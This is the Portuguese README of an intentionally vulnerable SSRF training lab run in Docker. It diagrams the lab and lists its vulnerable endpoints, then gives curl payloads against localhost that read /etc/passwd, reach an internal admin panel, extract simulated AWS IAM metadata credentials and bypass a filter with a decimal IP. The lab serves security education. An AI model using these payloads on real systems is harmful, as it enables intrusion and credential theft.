# SSRF Lab  -  Laboratório de Server-Side Request Forgery

Laboratório propositalmente vulnerável para estudo e prática de SSRF (Server-Side Request Forgery).

## ⚠️ Aviso

Este lab é **intencionalmente inseguro**. Não exponha na internet. Use apenas em ambiente local para fins educacionais.

## Arquitetura

```
┌─────────────────────────────────────────────────────────┐
│                    Rede Interna Docker                   │
│                                                         │
│  ┌──────────────┐    ┌──────────────┐                   │
│  │ Admin Panel  │    │    Redis     │                   │
│  │  :8081       │    │    :6379     │                   │
│  │ (interno)    │    │  (interno)   │                   │
│  └──────────────┘    └──────────────┘                   │
│                                                         │
│  ┌──────────────┐    ┌──────────────────────────────┐   │
│  │  Metadata    │    │   Vulnerable App (Flask)     │   │
│  │  :80         │    │   :5000 → exposta em :8080   │   │
│  │ (interno)    │    │                              │   │
│  │ 172.28.0.100 │    │   Endpoints:                 │   │
│  └──────────────┘    │   - /fetch?url= (SSRF)       │   │
│                      │   - /generate-pdf (SSRF)      │   │
│                      │   - /webhook (Blind SSRF)     │   │
│                      └──────────────────────────────┘   │
└─────────────────────────────────────────────────────────┘
```

## Como subir o lab

```bash
cd ssrf-lab/
docker-compose up -d --build
```

Verifique se está rodando:

```bash
curl http://localhost:8080/
```

## Endpoints vulneráveis

| Endpoint | Tipo | Descrição |
|----------|------|-----------|
| `GET /fetch?url=` | SSRF Clássico | Busca URL e retorna conteúdo |
| `GET /fetch-no-filter?url=` | SSRF sem filtro | Sem nenhuma proteção |
| `POST /generate-pdf` | SSRF via PDF | Gerador de PDF busca URL |
| `POST /webhook` | Blind SSRF | Faz request mas não retorna conteúdo |
| `GET /redirect?target=` | Open Redirect | Auxiliar para bypass de filtro |

## Exploração manual

### 1. Leitura de arquivos locais

```bash
curl "http://localhost:8080/fetch-no-filter?url=file:///etc/passwd"
```

### 2. Acesso ao painel admin interno

```bash
curl "http://localhost:8080/fetch-no-filter?url=http://admin-panel:8081/"
```

### 3. Exfiltração de metadados AWS

```bash
# Listar roles
curl "http://localhost:8080/fetch-no-filter?url=http://metadata:80/latest/meta-data/iam/security-credentials/"

# Extrair credenciais
curl "http://localhost:8080/fetch-no-filter?url=http://metadata:80/latest/meta-data/iam/security-credentials/prod-web-role"
```

### 4. Bypass de filtro com IP decimal

```bash
# 2130706433 = 127.0.0.1 em decimal
curl "http://localhost:8080/fetch?url=http://2130706433:5000/"
```

## Exploit automatizado

```bash
python3 exploit.py --target http://localhost:8080
```

## Parar o lab

```bash
docker-compose down -v
```

## Referências

- Post completo: https://renansj.dev/ssrf
- OWASP SSRF: https://owasp.org/www-community/attacks/Server_Side_Request_Forgery
- Capital One Breach (2019): https://krebsonsecurity.com/2019/07/capital-one-data-theft/
